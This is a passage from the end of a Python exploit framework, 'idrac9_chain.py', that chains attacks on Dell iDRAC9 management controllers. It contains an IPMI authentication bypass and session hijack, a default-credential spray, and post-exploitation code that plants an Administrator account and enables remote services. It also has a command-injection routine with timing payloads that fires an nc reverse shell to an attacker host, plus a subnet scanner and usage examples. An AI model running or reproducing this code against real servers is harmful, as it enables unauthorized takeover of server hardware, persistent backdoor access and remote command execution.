        return (d[1] >> 2, d[5], d[6:-1])

    def close(self):
        try: self.sock.close()
        except Exception: pass

def ipmi_open_session(host, port=623, hijack_sid=None, hijack_seq=None):
    """Activate a session with authType=NONE (cipher 0). If a captured session id
    and inbound sequence are supplied, reuse them instead - that is the hijack."""
    ip = Ipmi(host, port)
    if hijack_sid:
        ip.sid, ip.out_seq = hijack_sid, (hijack_seq or 0)
        Log.info(f"reusing captured session 0x{hijack_sid:08x} seq={ip.out_seq}")
        _, cmd, data = ip.rsp(ip.send(0x06, 0x01))
        if cmd == 0x01 and data and data[0] == 0:
            return ip, b""
    body = bytes([0x00, 0x04]) + b"\x00" * 16 + struct.pack("<I", 0)
    msg = _ipmi_msg(0x06, 0x3A, body)
    d = ip.raw(b"\x06\x00\xff\x07\x00\x10" + struct.pack("<H", len(msg) + 1)
               + b"\x00" * 8 + msg + b"\x00")
    m = _strip(d)
    if len(m) < 7 or m[5] != 0x3A or m[6] != 0:
        raise IOError("activate session refused")
    pl = m[6:-1]
    ip.in_seq = struct.unpack("<I", pl[2:6])[0]
    ip.sid = struct.unpack("<I", pl[6:10])[0]
    ip.out_seq = 1
    Log.ok(f"IPMI session established 0x{ip.sid:08x} (priv {pl[1]}, authType {pl[0]})")
    return ip, pl

def cve_2024_25943(ctx, hijack_sid=None, hijack_seq=None):
    if not udp_probe(ctx.a.target):
        ctx.note("CVE-2024-25943", "error", "IPMI over LAN not answering udp/623"); return False
    try:
        ip, _ = ipmi_open_session(ctx.a.target, hijack_sid=hijack_sid, hijack_seq=hijack_seq)
    except Exception as e:
        ctx.note("CVE-2024-25943", "patched", f"session activation failed: {e}"); return False
    try:
        _, _, dev = ip.rsp(ip.send(0x06, 0x01))
        if dev and dev[0] == 0:
            Log.ok(f"  BMC responded, device id 0x{dev[1]:02x} fw {dev[4:6].hex()}")
        _, _, st = ip.rsp(ip.send(0x00, 0x01))
        if st and st[0] == 0:
            Log.ok(f"  chassis power state 0x{st[1]:02x}")
        ctx.note("CVE-2024-25943", "vulnerable",
                 f"unauthenticated IPMI admin session 0x{ip.sid:08x}")
        ctx.session = ctx.session or {"kind": "ipmi", "user": "(bypass)", "sid": ip.sid}
        if ctx.a.power_cycle:
            Log.info("  issuing chassis power cycle")
            ip.send(0x00, 0x02, bytes([0x01]))
        return True
    finally:
        ip.close()

# ---------------------------------------------------------------------------
# stage 7 - credential spray
# ---------------------------------------------------------------------------

def login(ctx, user, pw):
    r = ctx.c.json("POST", "/session",
                   {"UserName": user, "Password": pw, "SessionType": "ForwardOnly"}, auth="none")
    tok = r.header("X-Auth-Token")
    if not tok and '"token"' in r.text:
        try: tok = json.loads(r.text).get("token")
        except Exception: pass
    if tok:
        ctx.c.token = tok
        if verify_session(ctx):
            ctx.session = {"kind": "web-token", "token": tok, "user": user}
            ctx.creds.append((user, pw)); Log.ok(f"authenticated as {user}"); return True
        ctx.c.token = None
    return False

def spray(ctx):
    if ctx.has_session(): return True
    pairs = list(DEFAULT_CREDS)
    if ctx.a.user: pairs.insert(0, (ctx.a.user, ctx.a.pw))
    for u, p in pairs:
        if login(ctx, u, p):
            ctx.note("creds", "vulnerable", f"known credential {u}:{p}"); return True
    ctx.note("creds", "patched", "no default credentials valid")
    return False

# ---------------------------------------------------------------------------
# stage 8 - post exploitation: become administrator
# ---------------------------------------------------------------------------

ATTR_CANDIDATES = {
    "SSH.1.Enable": "Enabled", "Telnet.1.Enable": "Enabled",
    "IPMILan.1.Enable": "Enabled", "Redfish.1.Enable": "Enabled",
    "WebServer.1.Enable": "Enabled", "SSH.1.Privilege": "Administrator",
    "IPMILan.1.Privilege": "Administrator", "Redfish.1.Privilege": "Administrator",
}

def gen_password(n=18):
    alpha = string.ascii_letters + string.digits + "!#%*-_=+"
    while True:
        p = "".join(random.SystemRandom().choice(alpha) for _ in range(n))
        if (any(c.islower() for c in p) and any(c.isupper() for c in p)
                and any(c.isdigit() for c in p) and any(c in "!#%*-_=+" for c in p)):
            return p

def make_admin(ctx):
    """Create an Administrator account, verify it, then open every remote service."""
    if not ctx.has_session() or ctx.session.get("kind") not in ("web-token", "cookie"):
        Log.warn("admin creation needs an authenticated web session"); return False
    user, pw = ctx.a.admin_user, (ctx.a.admin_pw or gen_password())
    Log.info(f"creating administrator '{user}'")
    r = ctx.c.json("POST", "/redfish/v1/AccountService/Accounts",
                   {"UserName": user, "Password": pw, "RoleId": "Administrator", "Enabled": True})
    if r.status in (200, 201, 204):
        Log.ok(f"account created: {user} / {pw}")
        ctx.note("postex", "vulnerable", f"admin account {user} created")
        ctx.creds.append((user, pw))
        acct = r.header("Location", "").rstrip("/").split("/")[-1]
        if acct:
            ctx.c.json("PATCH", f"/redfish/v1/AccountService/Accounts/{acct}",
                       {"Password": pw, "RoleId": "Administrator", "Enabled": True})
    else:
        Log.warn(f"account create returned {r.status}, trying legacy path")
        ctx.c.json("POST", "/restgui/account",
                   {"username": user, "password": pw, "privilege": "1"})

    old = ctx.c.token
    ctx.c.token = None
    if login(ctx, user, pw):
        Log.ok("new administrator verified - independent session established")
    else:
        Log.warn("new account not verified yet (may need a few seconds)")
        ctx.c.token = old

    r = ctx.c.json("PATCH", "/redfish/v1/Managers/iDRAC.Embedded.1/Attributes",
                   {"Attributes": ATTR_CANDIDATES})
    if r.status in (200, 204):
        Log.ok("SSH / Telnet / IPMI-over-LAN / Redfish enabled at Administrator privilege")
        ctx.note("postex", "vulnerable", "remote services enabled at Administrator privilege")
    else:
        Log.warn(f"bulk attribute patch returned {r.status}, going one by one")
        for k, v in ATTR_CANDIDATES.items():
            rr = ctx.c.json("PATCH", "/redfish/v1/Managers/iDRAC.Embedded.1/Attributes",
                            {"Attributes": {k: v}})
            if rr.status in (200, 204): Log.ok(f"  {k} -> {v}")
            time.sleep(0.2)
    return True

# ---------------------------------------------------------------------------
# stage 9 - CVE-2026-23855 OS command injection
# ---------------------------------------------------------------------------

INJ_ATTRS = [
    "NTPConfigGroup.1.NTP1", "NTPConfigGroup.1.NTP2", "NTPConfigGroup.1.NTP3",
    "SysLog.1.Server1", "SysLog.1.Server2", "SysLog.1.Server3",
    "RemoteHosts.1.IPv4Address", "RemoteHosts.1.IPv6Address",
    "SNMP.1.AgentCommunity", "SNMPTrapFormatGroup.1.Destination",
    "SMTP.1.SMTPServerIPAddress", "LDAPConfigGroup.1.Server",
    "Time.1.TimeZone", "Proxy.1.ServerAddress", "RemoteFileShare.1.ShareName",
]

PAYLOADS = [";sleep 5;", "|sleep 5", "$(sleep 5)", "`sleep 5`", "&sleep 5&",
            "127.0.0.1$(sleep 5)", "127.0.0.1;sleep 5;#", "'$(sleep 5)'"]

def cve_2026_23855(ctx, lhost=None, lport=None, command=None):
    """Timing oracle across shell-backed attribute handlers, then a blind reverse
    shell on the winning field."""
    if not ctx.has_session() or ctx.session.get("kind") not in ("web-token", "cookie"):
        Log.warn("command injection needs an admin session - run the chain first")
        ctx.note("CVE-2026-23855", "error", "no admin session available"); return False

    path = "/redfish/v1/Managers/iDRAC.Embedded.1/Attributes"
    hit = None
    for attr in INJ_ATTRS:
        for pl in PAYLOADS:
            t0 = time.time()
            r = ctx.c.json("PATCH", path, {"Attributes": {attr: f"127.0.0.1{pl}"}})
            dt = time.time() - t0
            if r.status in (200, 204) and dt >= 4.6:
                Log.vuln(f"injection confirmed: {attr} with '{pl}' ({dt:.1f}s)")
                hit = (attr, pl); break
            Log.dbg(f"  {attr} '{pl}' -> {r.status} {dt:.2f}s")
        if hit: break

    if not hit:
        ctx.note("CVE-2026-23855", "patched", "no timing delay on any handler"); return False

    attr, pl = hit
    ctx.note("CVE-2026-23855", "vulnerable", f"command injection in {attr}", payload=pl)
    if command:
        ctx.c.json("PATCH", path, {"Attributes": {attr: f"127.0.0.1;{command};"}})
        Log.ok(f"executed: {command}"); return True
    if lhost and lport:
        shell = (f"rm -f /tmp/.f;mkfifo /tmp/.f;cat /tmp/.f|/bin/sh -i 2>&1|"
                 f"nc {lhost} {lport} >/tmp/.f")
        ctx.c.json("PATCH", path, {"Attributes": {attr: f"127.0.0.1;{shell};"}})
        Log.ok(f"reverse shell fired -> {lhost}:{lport}")
        Log.info(f"start a listener first: nc -lvnp {lport}")
    return True

# ---------------------------------------------------------------------------
# orchestrator
# ---------------------------------------------------------------------------

def gate(ctx, cve):
    if ctx.a.force or not ctx.fw: return True
    if applicable(cve, ctx.fw) is False:
        Log.info(f"skip {cve} - firmware {ctx.fw} outside affected range")
        ctx.note(cve, "skipped", f"firmware {ctx.fw} not affected")
        return False
    return True

def run_chain(ctx):
    if not detect(ctx): return
    for cve, fn in (("CVE-2019-3706", cve_2019_3706), ("CVE-2019-3707", cve_2019_3707)):
        if ctx.has_session(): break
        if gate(ctx, cve):
            try: fn(ctx)
            except Exception as e: ctx.note(cve, "error", repr(e))

    if gate(ctx, "CVE-2019-3705"):
        try: cve_2019_3705(ctx, ctx.shellcode)
        except Exception as e: ctx.note("CVE-2019-3705", "error", repr(e))

    if gate(ctx, "CVE-2021-21538"):
        try: cve_2021_21538(ctx)
        except Exception as e: ctx.note("CVE-2021-21538", "error", repr(e))
    if gate(ctx, "CVE-2022-24422"):
        try: cve_2022_24422(ctx, ctx.a.vnc_pass, ctx.a.vnc_shot, ctx.a.vnc_keys)
        except Exception as e: ctx.note("CVE-2022-24422", "error", repr(e))
    if gate(ctx, "CVE-2024-25943"):
        try: cve_2024_25943(ctx, ctx.a.hijack_sid, ctx.a.hijack_seq)
        except Exception as e: ctx.note("CVE-2024-25943", "error", repr(e))

    if not ctx.has_session(): spray(ctx)
    if ctx.a.create_admin:
        try: make_admin(ctx)
        except Exception as e: ctx.note("postex", "error", repr(e))
    if gate(ctx, "CVE-2026-23855"):
        try: cve_2026_23855(ctx, ctx.a.lhost, ctx.a.lport, ctx.a.command)
        except Exception as e: ctx.note("CVE-2026-23855", "error", repr(e))

def run_single(ctx, cve):
    if not detect(ctx): return
    fns = {
        "CVE-2019-3706": cve_2019_3706,
        "CVE-2019-3707": cve_2019_3707,
        "CVE-2019-3705": lambda c: cve_2019_3705(c, c.shellcode),
        "CVE-2021-21538": cve_2021_21538,
        "CVE-2022-24422": lambda c: cve_2022_24422(c, c.a.vnc_pass, c.a.vnc_shot, c.a.vnc_keys),
        "CVE-2024-25943": lambda c: cve_2024_25943(c, c.a.hijack_sid, c.a.hijack_seq),
        "CVE-2026-23855": lambda c: cve_2026_23855(c, c.a.lhost, c.a.lport, c.a.command),
    }
    fn = fns.get(cve)
    if not fn: Log.err(f"unknown CVE {cve}"); return
    if not gate(ctx, cve) and not ctx.a.force: return
    if cve == "CVE-2026-23855" and not ctx.has_session(): spray(ctx)
    try: fn(ctx)
    except Exception as e: ctx.note(cve, "error", repr(e))

# ---------------------------------------------------------------------------
# scanning
# ---------------------------------------------------------------------------

def scan(ctx):
    import ipaddress
    hosts = list(ipaddress.ip_network(ctx.a.target, strict=False).hosts())[:4096]
    Log.info(f"sweeping {len(hosts)} addresses")
    found, lock = [], threading.Lock()

    def probe(ip):
        s = str(ip)
        if not tcp_open(s, ctx.a.port, 1.2): return
        try:
            r = Client(s, ctx.a.port, 3, 0).get("/", auth="none", timeout=3)
            if "idrac" in r.text.lower() or "idrac" in r.header("WWW-Authenticate").lower():
                with lock: found.append(s); Log.ok(f"  iDRAC at {s}")
        except Exception: pass

    ts = [threading.Thread(target=probe, args=(h,)) for h in hosts]
    for i in range(0, len(ts), ctx.a.threads):
        batch = ts[i:i + ctx.a.threads]
        for t in batch: t.start()
        for t in batch: t.join()
    Log.ok(f"{len(found)} host(s) found")
    for f in found: print(f)

# ---------------------------------------------------------------------------
# reporting
# ---------------------------------------------------------------------------

def report(ctx):
    if ctx.a.out:
        with open(ctx.a.out, "w") as f:
            json.dump({"tool": f"idrac9_chain {VERSION}", "target": ctx.a.target,
                       "port": ctx.a.port, "started": ctx.started.isoformat(),
                       "finished": datetime.now(timezone.utc).isoformat(),
                       "firmware": ctx.fw, "generation": ctx.gen, "model": ctx.model,
                       "session": ctx.session, "credentials": ctx.creds,
                       "results": ctx.results}, f, indent=2)
        Log.ok(f"report -> {ctx.a.out}")

    print("\n" + (C.B if Log.color else "") + "=" * 68)
    print(" CHAIN SUMMARY" + (C.R if Log.color else ""))
    print("=" * 68)
    for cve in CVE_ORDER:
        r = ctx.results.get(cve)
        st = r["status"] if r else "not run"
        col = {"vulnerable": C.GRN, "patched": C.RED, "skipped": C.DIM,
               "error": C.YEL}.get(st, C.WHT)
        print(f" {(col if Log.color else '')}{cve:<16}{C.R if Log.color else ''} "
              f"{st:<11} {(r or {}).get('detail', '')[:58]}")
    if ctx.creds:
        print("\n credentials:")
        for u, p in ctx.creds: print(f"   {u} : {p}")
    if ctx.session:
        print(f"\n session: {ctx.session.get('kind')} as {ctx.session.get('user')}")
    print("=" * 68)

# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        prog="idrac9_chain.py",
        description="iDRAC9 chained exploit framework "
                    "(3705/3706/3707/21538/24422/25943/23855)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  python3 idrac9_chain.py -t 10.0.0.10 --mode chain
  python3 idrac9_chain.py -t 10.0.0.10 -e CVE-2019-3706
  python3 idrac9_chain.py -t 10.0.0.10 -e CVE-2022-24422 --vnc-shot console.png
  python3 idrac9_chain.py -t 10.0.0.10 --mode cmd --lhost 10.0.0.5 --lport 4444
  python3 idrac9_chain.py -t 10.0.0.0/24 --scan""")
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("--user", default="root")
    ap.add_argument("--pw", default="calvin")
    ap.add_argument("-m", "--mode", default="chain",
                    choices=["chain", "recon", "auth", "console", "ipmi", "postex", "cmd", "all"])
    ap.add_argument("-e", "--exploit", action="append", default=[], metavar="CVE")
    ap.add_argument("--force", action="store_true", help="ignore firmware gating")
    ap.add_argument("--scan", action="store_true")
    ap.add_argument("--threads", type=int, default=64)
    ap.add_argument("--create-admin", action="store_true", default=True)
    ap.add_argument("--no-admin", dest="create_admin", action="store_false")
    ap.add_argument("--admin-user", default="svc_diag")
    ap.add_argument("--admin-pw", default=None, help="blank = random")
    ap.add_argument("--shellcode", default=None, help="hex blob for CVE-2019-3705")
    ap.add_argument("--hijack-sid", type=lambda x: int(x, 0), default=None)
    ap.add_argument("--hijack-seq", type=int, default=None)
    ap.add_argument("--vnc-pass", default=None)
    ap.add_argument("--vnc-shot", default=None)
    ap.add_argument("--vnc-keys", default=None)
    ap.add_argument("--lhost", default=None)
    ap.add_argument("--lport", default=None)
    ap.add_argument("--command", default=None)
    ap.add_argument("--power-cycle", action="store_true")
    ap.add_argument("--timeout", type=int, default=12)
    ap.add_argument("--retries", type=int, default=2)
    ap.add_argument("--proxy", default=None)
    ap.add_argument("-o", "--out", default=None)
    ap.add_argument("-v", "--verbose", action="store_true")
    ap.add_argument("-q", "--quiet", action="store_true")
    ap.add_argument("--no-color", action="store_true")
    a = ap.parse_args()

    Log.verbose, Log.quiet, Log.color = a.verbose, a.quiet, not a.no_color
    banner()

    ctx = Ctx(a); ctx.shellcode = a.shellcode
    try:
        if a.scan: scan(ctx)
        elif a.exploit:
            for cve in a.exploit: run_single(ctx, cve.upper())
        elif a.mode == "recon": detect(ctx)
        else: run_chain(ctx)
    except KeyboardInterrupt:
        Log.warn("interrupted")
    finally:
        report(ctx)

if __name__ == "__main__":
    main()
